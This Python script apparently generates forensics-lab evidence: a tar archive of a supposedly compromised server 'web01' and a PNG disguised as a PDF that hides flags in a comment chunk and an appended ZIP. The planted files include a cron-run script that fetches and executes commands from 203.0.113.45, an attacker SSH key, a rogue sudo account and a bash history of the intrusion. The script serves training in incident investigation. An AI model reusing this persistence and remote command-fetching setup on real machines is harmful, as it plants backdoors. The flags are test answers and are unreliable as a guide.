#!/usr/bin/env python3
# Dowody do pokoi forensics: kopia plików przejętego serwera web01 (ta sama historia co sprawy/auth.log)
# oraz plik z ukrytymi danymi. Wszystko deterministyczne: odpowiedzi w zadaniach zawsze się zgadzają.
import io
import os
import struct
import sys
import tarfile
import zipfile
import zlib
from datetime import datetime, timedelta, timezone

out = sys.argv[1]
TZ = timezone(timedelta(hours=1))


def ts(s):
    return int(datetime.strptime(s, '%Y-%m-%d %H:%M:%S').replace(tzinfo=TZ).timestamp())


OLD = '2026-10-14 09:12:00'
PASSWD = '''root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
jan:x:1000:1000:Jan Kowalski:/home/jan:/bin/bash
backup:x:1001:1001:kopie zapasowe:/home/backup:/bin/bash
'''
FILES = [
    # (ścieżka, czas zmiany, uprawnienia, treść)
    ('etc/hostname', OLD, 0o644, 'web01\n'),
    ('etc/hosts', OLD, 0o644, '127.0.0.1 localhost\n10.0.0.5 web01\n'),
    ('etc/os-release', OLD, 0o644, 'PRETTY_NAME="Ubuntu 24.04 LTS"\n'),
    ('etc/cron.d/sysstat', OLD, 0o644, '5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1\n'),
    ('etc/ssh/sshd_config', '2026-11-02 14:40:00', 0o644, 'Port 22\nPasswordAuthentication yes\nPermitRootLogin no\n'),
    ('home/jan/.bashrc', OLD, 0o644, '# ~/.bashrc\nalias ll="ls -la"\n'),
    ('home/jan/notatki.txt', '2026-11-28 16:03:12', 0o600, 'Zmienic haslo konta backup, jest slabe!\n'),
    ('home/backup/.bashrc', OLD, 0o644, '# ~/.bashrc\n'),
    ('home/backup/kopia.sh', '2026-11-20 11:30:00', 0o755, '#!/bin/sh\ntar czf /srv/kopie/www-$(date +%F).tar.gz /var/www/html\n'),
    ('var/www/html/index.html', '2026-11-30 10:00:00', 0o644, '<h1>Firma Kowalski</h1>\n'),
    ('var/www/html/kontakt.html', '2026-11-30 10:00:00', 0o644, '<p>biuro@firma.lab</p>\n'),
    ('var/log/README', OLD, 0o644, 'Logi z tej maszyny sa w sprawy/auth.log.\n'),
    # Po włamaniu (3 grudnia, logowanie atakującego o 02:21:37)
    ('home/backup/.ssh/authorized_keys', '2026-12-03 02:22:05', 0o600,
     'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIM2u0Zq0dGVzdGtsdWN6bGFib3JhdG9yaXVt kali@atak\n'),
    ('etc/passwd', '2026-12-03 02:23:41', 0o644, PASSWD + 'serwis2:x:1002:1002::/home/serwis2:/bin/sh\n'),
    ('etc/shadow', '2026-12-03 02:23:41', 0o640, 'root:*:20000:0:99999:7:::\nserwis2:$y$j9T$labo$ratorium:20425:0:99999:7:::\n'),
    ('etc/group', '2026-12-03 02:23:41', 0o644, 'root:x:0:\nsudo:x:27:jan,serwis2\nbackup:x:1001:\nserwis2:x:1002:\n'),
    ('home/serwis2/.profile', '2026-12-03 02:23:41', 0o644, '# ~/.profile\n'),
    ('var/tmp/.cache/aktualizuj.sh', '2026-12-03 02:24:10', 0o755,
     '#!/bin/sh\n# "aktualizacja" - co 5 minut pyta serwer atakujacego o polecenia\n'
     'curl -s http://203.0.113.45:8080/zadanie -o /var/tmp/.cache/z.sh && sh /var/tmp/.cache/z.sh\n'),
    ('etc/cron.d/aktualizacja', '2026-12-03 02:24:30', 0o644, '*/5 * * * * root /var/tmp/.cache/aktualizuj.sh\n'),
    ('home/backup/.bash_history', '2026-12-03 02:24:37', 0o600,
     'whoami\nid\nsudo -l\nmkdir -p ~/.ssh\nnano ~/.ssh/authorized_keys\nsudo useradd -m serwis2\nsudo usermod -aG sudo serwis2\n'
     'cd /var/tmp\nwget http://203.0.113.45/narzedzia.tar.gz\nmkdir .cache\nnano .cache/aktualizuj.sh\n'
     'sudo nano /etc/cron.d/aktualizacja\nrm narzedzia.tar.gz\nexit\n'),
]

with tarfile.open(os.path.join(out, 'kopia-web01.tar.gz'), 'w:gz', format=tarfile.GNU_FORMAT) as tar:
    dirs = {}
    for path, when, _, _ in FILES:
        parts = path.split('/')[:-1]
        for i in range(1, len(parts) + 1):
            d = '/'.join(parts[:i])
            dirs[d] = max(dirs.get(d, 0), ts(when))
    for d in sorted(dirs):
        ti = tarfile.TarInfo('web01/' + d)
        ti.type, ti.mode, ti.mtime, ti.uname, ti.gname = tarfile.DIRTYPE, 0o755, dirs[d], 'root', 'root'
        tar.addfile(ti)
    for path, when, mode, text in FILES:
        data = text.encode()
        ti = tarfile.TarInfo('web01/' + path)
        ti.size, ti.mode, ti.mtime, ti.uname, ti.gname = len(data), mode, ts(when), 'root', 'root'
        tar.addfile(ti, io.BytesIO(data))


# --- Plik z ukrytymi danymi: PNG udający PDF, z komentarzem i doklejonym archiwum ZIP ---
def chunk(kind, data):
    return struct.pack('>I', len(data)) + kind + data + struct.pack('>I', zlib.crc32(kind + data) & 0xffffffff)


w, h = 64, 32
rows = b''.join(b'\x00' + bytes(v for x in range(w) for v in (x * 4, y * 8, 120)) for y in range(h))
png = (b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', w, h, 8, 2, 0, 0, 0))
       + chunk(b'tEXt', b'Comment\x00PA{strings_widzi_tekst}')
       + chunk(b'IDAT', zlib.compress(rows, 9)) + chunk(b'IEND', b''))
buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
    info = zipfile.ZipInfo('tajne.txt', date_time=(2026, 12, 3, 2, 30, 0))
    info.compress_type = zipfile.ZIP_DEFLATED
    z.writestr(info, 'Wynik eksportu bazy klientow (fragment).\n' * 20 + 'PA{dane_po_koncu_pliku}\n')
with open(os.path.join(out, 'faktura.pdf'), 'wb') as f:
    f.write(png + buf.getvalue())
os.utime(os.path.join(out, 'faktura.pdf'), (ts('2026-12-03 02:30:00'),) * 2)
